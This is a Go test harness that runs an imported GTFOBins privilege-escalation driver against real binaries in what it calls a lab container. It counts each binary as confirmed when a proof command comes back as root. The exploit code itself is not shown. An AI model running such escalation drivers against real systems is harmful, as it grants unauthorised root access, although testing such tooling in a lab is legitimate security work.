//go:build linux

// Command ptyprobe verifies the interactive GTFOBins driver against REAL
// binaries in a lab container. A verification harness, not a product surface.
package main

import (
	"fmt"
	"os"
	"os/exec"
	"strings"

	"internal/sync-mesh/pkg/privesc"
)

func main() {
	only := ""
	if len(os.Args) > 1 {
		only = os.Args[1]
	}
	var ok, fail, skip int
	for _, g := range privesc.GTFObins {
		if g.PTY == nil {
			continue
		}
		if only != "" && g.Bin != only {
			continue
		}
		if _, err := exec.LookPath(g.Bin); err != nil {
			fmt.Printf("  —  %-12s nicht installiert\n", g.Bin)
			skip++
			continue
		}
		out, err := privesc.ExploitPTYForTest(g.Bin, g.PTY, "id -u; echo PROOF-$(id -un)")
		clean := strings.ReplaceAll(strings.TrimSpace(out), "\n", " | ")
		switch {
		case err != nil:
			fmt.Printf("  ✗  %-12s %s\n", g.Bin, strings.ReplaceAll(err.Error(), "\n", " ⏎ "))
			fail++
		case strings.Contains(out, "PROOF-root") && strings.Contains(out, "0"):
			fmt.Printf("  ✓  %-12s %s\n", g.Bin, clean)
			ok++
		default:
			fmt.Printf("  ✗  %-12s lief, aber nicht als root: %q\n", g.Bin, clean)
			fail++
		}
	}
	fmt.Printf("\n  %d bestätigt als root, %d gescheitert, %d nicht installiert\n", ok, fail, skip)
	if fail > 0 {
		os.Exit(1)
	}
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		s = s[:i]
	}
	if len(s) > 150 {
		s = s[:149] + "…"
	}
	return s
}
